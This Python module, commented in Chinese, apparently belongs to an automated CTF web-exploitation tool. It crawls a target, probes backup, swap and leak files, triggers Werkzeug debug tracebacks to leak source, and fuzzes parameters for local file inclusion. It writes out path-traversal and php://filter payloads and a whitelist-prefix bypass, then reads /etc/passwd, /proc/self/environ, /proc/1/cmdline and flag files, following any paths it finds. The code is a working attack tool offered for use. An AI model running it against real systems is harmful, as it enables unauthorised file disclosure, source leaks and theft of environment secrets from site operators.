# -*- coding: utf-8 -*-
"""模块一: 源码直读。

备份文件/敏感路径/PHP 包装器/路径遍历/备份包解包 → 扫描 flag。
流程: 基线(随机 404) → BFS 爬页面 → 敏感路径/备份矩阵探测 → LFI 参数 fuzz
(预过滤 4 载荷/参数 → 可疑参数全量包装器矩阵深挖 → 跟读 flag 类文件)。

修复项: _base_len/_base_body 现都在 __init__ 显式初始化(原版 _base_body
靠 getattr 兜底, 与 _base_len 风格不一致)。
另: _probe_param 回传 {t} 模板(原版回格式化实例, _exploit_param 无法换目标
复用、判重又把载荷全部跳过 → 跟读零请求); 跟读队列优先取探测期挖到的线索。
"""

from __future__ import annotations

import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import requests

from ..ctx import Ctx
from ..flags import b64_decode_blobs, find_flags, utf7_decode_blobs
from ..htmlparse import ASSET_RE, COMMENT_RE, HREF_RE, TOKEN_RE, discover_params_all
from ..http import make_query
from ..payloads import expand_trunc_depths, truncation_wrappers
from ..sourceutils import (flag_paths_from_read, unpack_archive,
                             vim_swap_text)
from ..wordlists import (ARCHIVES, BACKUP_BASES, BACKUP_SUFFIXES, FLAG_PATHS,
                         LEAK_PATHS, LFI_MARKERS, LFI_PARAM_NAMES,
                         LFI_QUICK_MARKERS, LFI_TRUNC_PREFIXES, LFI_WRAPPERS,
                         PHP_FILTERS)

# strstr 型白名单拒绝话术: "Sorry, we currently only support woofers"
WL_REJECT_RE = re.compile(
    r"sorry|only\s+support|不允许|只支持|not\s+now|we\s+only", re.I)
_WL_NOISE = {"sorry", "currently", "only", "support", "here", "cheer",
             "index", "php", "page", "please", "visit", "welcome", "hello",
             "this", "that", "with", "your", "file", "files", "upload",
             "woofersand", "meowersand"}


def wl_words(text: str) -> List[str]:
    """从拒绝话术句窗口里挖白名单候选词(单一功能: 白名单词提取)。

    只取拒绝短语前后 ~140 字符窗口: 整页 HTML 的 head/meta/charset 会
    把名额吃光, 真正的白名单词(woofers/meowers)紧贴拒绝语。"""
    out = []
    for m in WL_REJECT_RE.finditer(text or ""):
        window = text[max(0, m.start() - 40):m.end() + 140]
        for w in re.findall(r"[A-Za-z]{4,12}", window):
            if w.lower() in _WL_NOISE or w in out:
                continue
            out.append(w)
        if out:
            break
    return out[:6]


class SourceReader:
    name = "read"
    label = "源码直读"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self.base = ctx.cfg.url if ctx.cfg.url.endswith("/") else ctx.cfg.url + "/"
        self.origin = "{0.scheme}://{0.netloc}/".format(urlparse(self.cfg.url))
        self._base_len = -1
        self._base_body: Optional[str] = None
        self.pages: List[Tuple[str, str]] = []   # 爬到的 (url, body)
        self._trunc_prefixes: List[str] = []    # 截断绕过族前缀(本地文件名)
        self._lfi_leads: List[str] = []         # 探测期内容里挖到的 flag 路径线索(跟读队列种子)

    # ---------- 工具 ----------
    def _url(self, path: str) -> str:
        return urljoin(self.origin if path.startswith("/") else self.base, path)

    def _alive(self, r: Optional[requests.Response]) -> bool:
        if r is None or r.status_code != 200:
            return False
        if not r.content:
            return False
        if self._base_len >= 0 and abs(len(r.content) - self._base_len) < 8:
            # 与随机 404 页面几乎一样 → 视为不存在
            if self._base_body is not None and r.text == self._base_body:
                return False
        return True

    def _scan_body(self, text: str, where: str) -> List[str]:
        self.ctx.add_source(where, text)
        # 拆半 flag(robots.txt 有头无}/备份里有}无头)在此积累拼合
        self.ctx.note_fragments(text, where)
        found = []
        for chunk in [text] + b64_decode_blobs(text) + utf7_decode_blobs(text):
            # 源码体(PHP 标签/变量赋值)里的 flag 多是随源码分发的样例/占位,
            # 记线索不停机; 纯文本/动态响应里的 flag 才是真命中
            halt = not re.search(r"<\?php|<\?=|\$\w+\s*=", chunk)
            for f in find_flags(chunk, self.cfg.flag_policy):
                self.ctx.add_flag(f, where, halt=halt)
                found.append(f)
        return found

    # ---------- 主流程 ----------
    def run(self) -> None:
        self._baseline()
        pages = self._crawl()
        if self.ctx.stopped:
            return
        self._scan_js_assets(pages)
        if self.ctx.stopped:
            return
        self._debug_face(pages)
        if self.ctx.stopped:
            return
        self._probe_paths()
        if self.ctx.stopped:
            return
        self._lfi_fuzz()

    # ---------- Werkzeug 调试错误面 ----------
    WERKZEUG_RE = re.compile(r"Werkzeug Debugger|werkzeug\.js|__debugger__=yes", re.I)
    # 参数样词: "give me number1 and number2" 这类文案里的 number1/id2 型词
    PARAMISH_RE = re.compile(r"\b([a-z][a-z0-9_]{1,14}\d)\b")

    def _debug_face(self, pages: List[Tuple[str, str]]) -> None:
        """调试错误页源码泄露(单一攻击点: 数组参数触发详细回溯)。

        Werkzeug 调试器的回溯页会带出应用源码行; 纯类型错误(字符串)
        只给帧引用, 而数组参数(TypeError: int() argument must be...)
        的回溯直接渲染源码, flag 常就写在被带出的行里。
        爬取永远拿不到错误页: ①已见签名直接数组重放 ②未见签名时
        按文案里的参数样词发垃圾值先触发一次报错。
        """
        for page_url, text in pages:
            if self.ctx.stopped:
                return
            sig = bool(self.WERKZEUG_RE.search(text or ""))
            names: List[str] = []
            if sig:
                names = [n for n, _s in discover_params_all(text or "", page_url)]
                names += re.findall(r"[?&](\w+)=", text or "")[:6]
            else:
                # 参数样词探测: 文案点名的参数(number1/number2)发非数字触发
                cand = [w for w in self.PARAMISH_RE.findall(
                    re.sub(r"<[^>]+>", " ", text or ""))][:3]
                if len(cand) < 1:
                    continue
                try:
                    r = self.ctx.get(page_url,
                                     params={w: "zzerr" for w in cand})
                except Exception:
                    continue
                if r is None or not self.WERKZEUG_RE.search(r.text or ""):
                    continue
                self.log.ok(f"调试错误面: 参数样词 {cand} 触发调试回溯 @ {page_url}")
                names = cand
                text = r.text or ""
            tried = set()
            for name in dict.fromkeys(names):
                if not name or name.startswith("__") or name in tried:
                    continue
                tried.add(name)
                # 其余参数补正常值: 缺参常走 else 分支根本不进危险语句
                extra = {n: "1" for n in names if n != name}
                try:
                    u = make_query(page_url, name + "[]", "1")
                    r = self.ctx.get(u, params=extra)
                except Exception:
                    continue
                if r is None:
                    continue
                body = r.text or ""
                if body == text:
                    continue          # 与触发页相同, 无新信息
                self.log.ok(f"调试错误面: {name}[]= 触发详细回溯 @ {page_url}")
                self._scan_body(body, f"debug-face {name}[] @ {page_url}")
                if self.ctx.stopped:
                    return

    def _baseline(self) -> None:
        r = self.ctx.get(urljoin(self.origin, "/oneshot_not_exist_%d" % int(time.time())))
        if r is not None and r.status_code == 200:
            self._base_len = len(r.content)
            self._base_body = r.text
        else:
            self._base_len = -1
            self._base_body = None

    # ---------- 页面爬取 ----------
    def _extract_links(self, text: str, base: str) -> List[str]:
        out = []
        for m in HREF_RE.finditer(text or ""):
            u = m.group(1).strip()
            if u.startswith(("#", "javascript:", "mailto:", "data:", "tel:")):
                continue
            out.append(urljoin(base, u))
        for m in COMMENT_RE.finditer(text or ""):
            for tok in TOKEN_RE.findall(m.group(1)):
                out.append(urljoin(base, tok.lstrip("./")))
        return [u for u in out if not ASSET_RE.search(urlparse(u).path)]

    def _scan_js_assets(self, pages: List[Tuple[str, str]]) -> None:
        """抓取页面引用的 JS 资产内容并过 flag/路径识别。

        纯前端逻辑题(2048/小游戏/Canvas)把 flag 硬编码在 js 里,
        不抓 js 这类题整个工具是瞎的。css/图片仍跳过。
        """
        urls, seen = [], set()
        for page_url, text in pages:
            for m in HREF_RE.finditer(text or ""):
                u = urljoin(page_url, m.group(1).strip())
                if u in seen or not u.lower().split("?")[0].endswith(".js"):
                    continue
                if urlparse(u).netloc != urlparse(self.cfg.url).netloc:
                    continue
                seen.add(u)
                urls.append(u)
        for u in urls[:12]:
            if self.ctx.stopped:
                return
            try:
                r = self.ctx.http.get(u)
            except Exception:
                continue
            if r is None or r.status_code != 200:
                continue
            body = (r.text or "")[:262144]
            if len(body) < 32:
                continue
            self.log.detail(f"JS 资产扫描: {u} ({len(body)}B)")
            self._scan_body(body, u)

    def _crawl(self) -> List[Tuple[str, str]]:
        """从首页 BFS 爬页面: href/src/action + HTML 注释里的路径词 + 30x Location。
        注释与跳转响应体常藏隐藏入口(如 <!-- secr3t.php -->), 所以不自动跟随
        重定向——先扫 30x 响应体, Location 目标单独入队。"""
        import requests as _rq
        queue = [self.cfg.url]
        seen = {self.cfg.url.split("#")[0]}
        out: List[Tuple[str, str]] = []
        while queue and len(out) < 24:
            url = queue.pop(0)
            if self.ctx.stopped:
                break
            try:
                r = self.ctx.http.get(url, allow_redirects=False)
            except _rq.RequestException:
                continue
            if r is None or (r.status_code >= 400 and r.status_code not in (401, 403)):
                continue
            text = r.text or ""
            out.append((url, text))
            self._scan_body(text, url)
            links = self._extract_links(text, url)
            loc = r.headers.get("Location", "")
            if loc:
                links.append(urljoin(url, loc))
            for u in links:
                u = u.split("#")[0]
                if (u and u not in seen
                        and urlparse(u).netloc == urlparse(self.cfg.url).netloc):
                    seen.add(u)
                    queue.append(u)
        if len(out) > 1:
            self.log.info(f"页面爬取: {len(out)} 个页面/跳转")
        self.pages = out
        return out

    def _probe_paths(self) -> None:
        paths = list(dict.fromkeys(FLAG_PATHS + ARCHIVES + LEAK_PATHS))
        # 备份文件: 基名 × 后缀
        for b in BACKUP_BASES:
            for suf in BACKUP_SUFFIXES:
                paths.append("/" + b + suf)
            paths.append("/." + b + ".swp")
        # BACKUP_BASES×后缀矩阵会与 ARCHIVES 撞出同名路径(www+.zip=/www.zip),
        # 最终列表再过一遍去重, 免同一文件报两次
        urls = [(p, self._url(p)) for p in dict.fromkeys(paths)]
        self.log.info(f"敏感路径/备份文件探测: {len(urls)} 个")

        def job(item):
            p, u = item
            return p, u, self.ctx.http.get(u)

        with ThreadPoolExecutor(max_workers=self.cfg.threads) as ex:
            for fut in as_completed([ex.submit(job, it) for it in urls]):
                p, u, r = fut.result()
                if self.ctx.stopped:
                    continue
                if not self._alive(r):
                    continue
                entries = unpack_archive(p, r.content)
                if entries:
                    # 备份包: 逐条目扫 flag/登记源码(原始二进制不当文本扫, 防乱码误报)
                    self.log.info(f"备份包解包: {u} → {len(entries)} 个文件")
                    found = []
                    for name, raw in entries:
                        found += self._scan_body(
                            raw.decode("utf-8", errors="replace"), f"{u}!{name}")
                else:
                    text = r.text or ""
                    found = self._scan_body(text, f"{u}")
                    # vim swap 备份: 二进制格式, 剥块提取可读文本再扫
                    if p.lower().endswith((".swp", ".swo")):
                        swap = vim_swap_text(r.content)
                        if swap:
                            found += self._scan_body(swap, f"{u}!vimswap")
                desc = f"命中可访问文件: {u} ({len(r.content)} bytes)"
                if found:
                    self.ctx.add_finding(self.label, "flag", desc + f" -> {found[0]}")
                else:
                    # 只记录高价值泄露(源码/备份/配置), 避免噪音
                    if any(k in p for k in (".bak", ".swp", ".old", ".git", ".env",
                                            ".zip", ".tar", ".sql", ".src", "~",
                                            "phpinfo", "config", "backup")):
                        self.ctx.add_finding(self.label, "leak", desc)

    def _lfi_fuzz(self) -> None:
        home = self.ctx.cached(self.cfg.url)
        if home is None:
            self.log.warn("首页不可达, 跳过 LFI 参数 fuzz")
            return
        pages = self.pages or [(self.cfg.url, home.text or "")]
        # 参数来源: 每个爬到的页面上出现的参数(挂它自己的 URL) +
        # 常见 LFI 参数名对脚本类页面各测一轮(隐藏入口多是 ?file= 这类)
        items: List[Tuple[str, str]] = []
        seen = set()

        def add(name: str, sample: str) -> None:
            key = (name, sample)
            if key not in seen:
                seen.add(key)
                items.append(key)

        for url, page_html in pages:
            self._scan_body(page_html, url)
            for name, u in discover_params_all(page_html, url):
                add(name, u)
        # 常用 LFI 参数名对脚本类页面各测一轮: 叶子页(无查询参数)优先——
        # 隐藏入口常是 secr3t.php 这类裸脚本页, 带参数的页面排后; 限 8 页控量
        script_pages = [u for u, _ in pages
                        if _SCRIPT_PAGE_RE.search(u)]
        script_pages.sort(key=lambda u: ("?" in u, len(u)))
        for p in list(dict.fromkeys([self.cfg.url] + script_pages))[:8]:
            for name in LFI_PARAM_NAMES:
                add(name, p)
        self.log.info(f"LFI 参数 fuzz: {len(items)} 个候选参数 (先预过滤, 再对可疑参数全量深挖)")

        # 截断绕过族前缀: 爬到的本地文件名(白名单/校验前缀的天然候选) + 通用集合。
        # 校验只看 `?` 前缀时, 常规遍历载荷 100% 被拒, 只有这类 payload 能确认 LFI
        leaf: List[str] = []
        for u, _ in pages:
            b = urlparse(u).path.rsplit("/", 1)[-1]
            if re.fullmatch(r"[\w.\-]{1,40}\.(?:php\d?|phtml|asp|aspx|jsp|txt|html|inc)",
                            b or "", re.I):
                leaf.append(b)
        self._trunc_prefixes = list(dict.fromkeys(leaf + LFI_TRUNC_PREFIXES))[:6]

        # 基线按 sample 只取一次, 避免每个参数重复请求
        bases: Dict[str, str] = {}
        for _, sample in items:
            if sample not in bases:
                r = self.ctx.cached(sample)
                bases[sample] = (r.text or "") if r is not None else ""

        # 页面稳定性预检(每 sample 多发 1 次): 响应含随机 token/时间戳时
        # "text != 基线" 恒真, 264 个参数会全部被判可疑进深挖(≈2 万请求)。
        # 不稳定页关掉 diff 判据, 只认 LFI 标记/解码命中这类内容证据。
        stable: Dict[str, bool] = {}
        for sample, bt in bases.items():
            r = self.ctx.get(sample)
            stable[sample] = r is not None and (r.text or "") == bt
        noise = [s for s, ok in stable.items() if not ok]
        if noise:
            self.log.info(f"页面响应不稳定({len(noise)} 个): {', '.join(noise[:3])} ... "
                          f"→ LFI 预过滤改用内容证据, 不认'与基线不同'")

        # 预过滤: 每参数只发少量代表性载荷; 响应与基线完全一致则淘汰, 免掉全量矩阵
        quick = [
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
            "/flag",
        ]
        # 截断绕过载荷必须进预过滤: 这类参数上常规载荷全被校验拒掉,
        # 不带截断样本就永远"与基线一致"被淘汰, 深挖轮根本轮不到它
        for w in truncation_wrappers(self._trunc_prefixes[:2], [6]):
            quick.append(w.format(t="/etc/passwd"))
        total = len(items)
        done = [0]
        lock = threading.Lock()

        def quick_job(item):
            param, sample = item
            bt = bases.get(sample, "")
            sample_stable = stable.get(sample, True)
            interesting = False
            try:
                if not self.ctx.stopped:
                    for payload in quick:
                        r = self.ctx.get(make_query(sample, param, payload))
                        if r is None or r.status_code != 200:
                            continue
                        text = r.text or ""
                        if text != bt and sample_stable:
                            interesting = True
                            break
                        if any(m in text for m in LFI_QUICK_MARKERS):
                            interesting = True
                            break        # 系统文件签名: 噪声页上唯一可靠的明文证据
                        if self._scan_body(text, f"LFI {param}={payload}"):
                            interesting = True
                            break
                        decoded = b64_decode_blobs(text) + utf7_decode_blobs(text)
                        if decoded and any(m in d for d in decoded for m in LFI_MARKERS):
                            interesting = True
                            break
            except Exception as e:
                self.log.detail(f"LFI 预过滤异常 {param}: {e}")
            with lock:
                done[0] += 1
                n = done[0]
            self.log.info(f"LFI 参数 [{n}/{total}] {param}: "
                          f"{'可疑, 进入深挖' if interesting else '无注入迹象'}")
            if interesting:
                self.ctx.add_lfi_point(param, sample)
            return param, sample, interesting

        with ThreadPoolExecutor(max_workers=self.cfg.threads) as ex:
            results = list(ex.map(quick_job, items))

        suspects = [(p, s) for p, s, ok in results if ok]
        if not suspects:
            self.log.info("LFI 预过滤完成: 无参数表现出文件包含迹象")
            return
        self.log.info(f"LFI 深挖: {len(suspects)}/{total} 个可疑参数 × 全量包装器矩阵")

        def deep_job(item):
            param, sample = item
            try:
                if self.ctx.stopped:
                    return
                ok_wrappers = self._probe_param(param, sample, bases.get(sample, ""))
                if ok_wrappers:
                    self._exploit_param(param, sample, ok_wrappers)
            except Exception as e:
                self.log.detail(f"LFI 深挖异常 {param}: {e}")

        with ThreadPoolExecutor(max_workers=min(self.cfg.threads, 4)) as ex:
            list(ex.map(deep_job, suspects))

    def _probe_param(self, param: str, sample: str, base_text: str = "") -> List[str]:
        """用 /etc/passwd + php://filter 探测可用包装器, 返回成功的 payload 模板。

        返回的必须是模板——`{t}` 占位原样保留(如 hint.php?/../../../../{t}),
        _exploit_param 才能按跟读目标逐个 .format 复用; 无 `{t}` 的直读载荷
        原样返回。直读命中同时视为恒等模板 `{t}` 可用(同一请求就是
        `{t}`.format(t=载荷)), 跟读换目标时可用恒等模板。
        命中内容里挖到的路径线索进 self._lfi_leads, 供跟读队列优先取用。
        """
        ok: List[str] = []
        if not base_text:
            baseline = self.ctx.cached(sample)
            base_text = (baseline.text if baseline is not None else "") or ""
        # (kind, 模板, 实发 payload): 探测发格式化后的实例, 回传保留模板
        tests: List[Tuple[str, str, str]] = []
        for w in LFI_WRAPPERS:
            for t in ("/etc/passwd", "etc/passwd"):
                tests.append(("passwd", w, w.format(t=t)))
        for w in PHP_FILTERS:
            for t in ("index.php", "flag.php", "config.php"):
                tests.append(("filter", w, w.format(t=t)))
        # 校验截断绕过族: 合法文件名前缀 + `?/` + 遍历(PHP 路径归一化折叠 ..)
        for w in truncation_wrappers(self._trunc_prefixes):
            for t in ("/etc/passwd", "etc/passwd"):
                tests.append(("passwd", w, w.format(t=t)))
        # 直接读 flag 类文件 + 本地文件名直读:
        # 白名单页/隐藏提示页的内容进 _scan_body 与提示挖路径
        for name in ["/flag", "flag", "flag.php"] + list(self._trunc_prefixes):
            tests.append(("direct", name, name))

        seen = set()
        reported = False
        for kind, template, payload in tests:
            if self.ctx.stopped:
                break
            if payload in seen:
                continue
            seen.add(payload)
            url = make_query(sample, param, payload)
            r = self.ctx.get(url)
            if r is None or r.status_code != 200 or not r.content:
                continue
            text = r.text or ""
            if text == base_text and kind != "direct":
                continue
            hit = any(m in text for m in LFI_MARKERS)
            decoded = b64_decode_blobs(text) + utf7_decode_blobs(text)
            if decoded and any(m in d for d in decoded for m in LFI_MARKERS):
                hit = True
            # strstr 型白名单拒绝("Sorry, we only support woofers"):
            # 拒绝话术里挖词重试——<词>/../ 前缀直读 + filter 内嵌前缀读源码
            # (include 执行型目标 flag 常在被执行掉的注释里, 必须读源码形态;
            #  服务端常给 include 追加 .php, 直读目标用裸名)(单一攻击点:
            # 白名单前缀绕过)
            if not hit and WL_REJECT_RE.search(text):
                for word in wl_words(text):
                    tgt = payload.rsplit("/", 1)[-1] or "flag"
                    variants = []
                    if "resource=" in payload:
                        wl0 = payload.replace("resource=", "resource=" + word + "/../")
                        variants.append((wl0, template.replace(
                            "resource=", "resource=" + word + "/../")))
                        wl1 = ("php://filter/convert.base64-encode"
                               "/resource=" + word + "/../" + tgt)
                        variants.append((wl1, wl1))
                    else:
                        variants.append((word + "/../" + payload,
                                         word + "/../" + template))
                        wl1 = ("php://filter/convert.base64-encode"
                               "/resource=" + word + "/../" + tgt)
                        variants.append((wl1, wl1))
                    for wl, tpl2 in variants:
                        if wl in seen:
                            continue
                        seen.add(wl)
                        r2 = self.ctx.get(make_query(sample, param, wl))
                        if r2 is None or r2.status_code != 200:
                            continue
                        t2 = r2.text or ""
                        d2 = b64_decode_blobs(t2) + utf7_decode_blobs(t2)
                        if any(m in t2 for m in LFI_MARKERS) or \
                                any(m in d for d in d2 for m in LFI_MARKERS) or \
                                find_flags(t2, self.cfg.flag_policy) or \
                                find_flags("".join(d2), self.cfg.flag_policy):
                            text = t2
                            r = r2
                            payload = wl
                            template = tpl2
                            decoded = d2
                            hit = True
                            self.log.detail(f"白名单前缀绕过: {param} 词={word}")
                            break
                    if hit:
                        break
            if not hit and find_flags(text, self.cfg.flag_policy):
                hit = True        # 响应里出现 flag: 任何载荷类下都是强证据
            if not hit and kind == "direct":
                # 本地文件直读的内容证据: 源码签名或提示语挖到路径才算,
                # 纯粹把参数名回显出来的页面不算(防回显型误报)
                if re.search(r"<\?php|<\?=", text) or flag_paths_from_read(text):
                    hit = True
            if hit:
                if template not in ok:
                    ok.append(template)
                if "{t}" not in template and "{t}" not in ok:
                    ok.append("{t}")        # 直读命中 = 恒等模板可用
                for np in flag_paths_from_read(text):
                    if np not in self._lfi_leads:
                        self._lfi_leads.append(np)
                if not reported:
                    reported = True
                    self.ctx.add_finding(
                        self.label, "lfi",
                        f"LFI 参数可控: {param} @ {sample}",
                        payload=payload,
                        evidence=text.strip()[:160],
                    )
                else:
                    self.log.detail(f"LFI 通配 payload 命中: {param}={payload}")
                self._scan_body(text, f"LFI {param}={payload}")
                for d in decoded:
                    self.log.detail(f"php://filter 解码 {param}={payload}: {d.strip()[:100]}")
                    self._scan_body(d, f"LFI base64 {param}={payload}")
                    for np in flag_paths_from_read(d):
                        if np not in self._lfi_leads:
                            self._lfi_leads.append(np)
        return ok

    def _exploit_param(self, param: str, sample: str, wrappers: List[str]) -> None:
        """确认 LFI 后按模板跟读 flag 类文件; 读到的内容里再挖路径(如 /proc/1/cmdline 里的
        `echo $FLAG > /weird`)继续跟读。

        wrappers 是 _probe_param 回传的模板/固定载荷: 只有带 `{t}` 的模板能换
        目标复用, 固定载荷(直读)在探测时已读过内容, 不进跟读循环。
        """
        read_targets = [
            "/flag", "/flag.txt", "flag", "flag.php", "/flag/flag",
            "/home/ctf/flag", "/var/www/html/flag.php", "config.php",
            "/proc/self/environ", "/proc/1/cmdline", "/start.sh",
            "/var/www/html/index.php",
        ]
        # 深段截断模板反推浅段: 命中的往往是深段(passwd 在 webroot 下好几级),
        # 但 webroot 同层文件要浅段才能读到
        templates = [w for w in wrappers if "{t}" in w]
        templates = templates + expand_trunc_depths(templates)
        # 判重表只记实发 payload: 不能拿模板预填——模板格式化前后不相等,
        # 预填会把"固定载荷"类整条跳过, 而预填模板又形同虚设
        tested: set = set()
        # 跟读队列: 探测期挖到的线索(提示页里的真名)最优先, 其次通用 flag
        # 路径, 本地文件名(白名单提示页)兜底——内容再挖出的新线索动态追加
        queue: List[str] = []
        for p in list(self._lfi_leads) + read_targets + self._trunc_prefixes:
            if p not in queue:
                queue.append(p)
        qi = 0
        while qi < len(queue):
            t = queue[qi]
            qi += 1
            for w in templates:
                if self.ctx.stopped:
                    return
                payload = w.format(t=t)
                if payload in tested:
                    continue
                tested.add(payload)
                url = make_query(sample, param, payload)
                r = self.ctx.get(url)
                if r is None or r.status_code != 200 or not r.content:
                    continue
                text = r.text or ""
                found = self._scan_body(text, f"LFI {param}={payload}")
                for d in b64_decode_blobs(text) + utf7_decode_blobs(text):
                    found += self._scan_body(d, f"LFI base64 {param}={payload}")
                if found:
                    self.ctx.add_finding(
                        self.label, "flag",
                        f"LFI 读取 {t} 成功", payload=payload,
                    )
                for np in flag_paths_from_read(text):
                    if np not in queue:
                        queue.append(np)
                        self.log.detail(f"LFI 跟进读取: {np} (来自 {t})")


_SCRIPT_PAGE_RE = re.compile(r"\.(?:php\d?|phtml|asp|aspx|jsp)(?:$|[?/])", re.I)
